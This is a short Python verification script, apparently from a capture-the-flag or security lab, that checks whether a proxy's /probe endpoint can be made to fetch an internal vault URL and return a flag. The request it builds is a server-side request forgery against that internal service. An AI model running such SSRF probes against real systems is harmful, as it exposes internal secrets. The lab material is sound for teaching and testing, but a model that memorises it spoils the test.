import json
import os
import urllib.parse
import urllib.request


def verify() -> None:
    proxy_url = os.environ.get("EH_PROXY_URL", "http://127.0.0.1:8080")
    lab_host = os.environ.get("EH_LAB_HOST", "k3s-pivot.labs.localhost")
    target = urllib.parse.quote("http://internal-vault:9000/secret", safe="")
    req = urllib.request.Request(f"{proxy_url}/probe?url={target}", headers={"Host": lab_host})
    with urllib.request.urlopen(req, timeout=8) as resp:
        data = json.loads(resp.read().decode("utf-8"))
        assert resp.status == 200
        assert "EH{" in data["body"]


if __name__ == "__main__":
    verify()
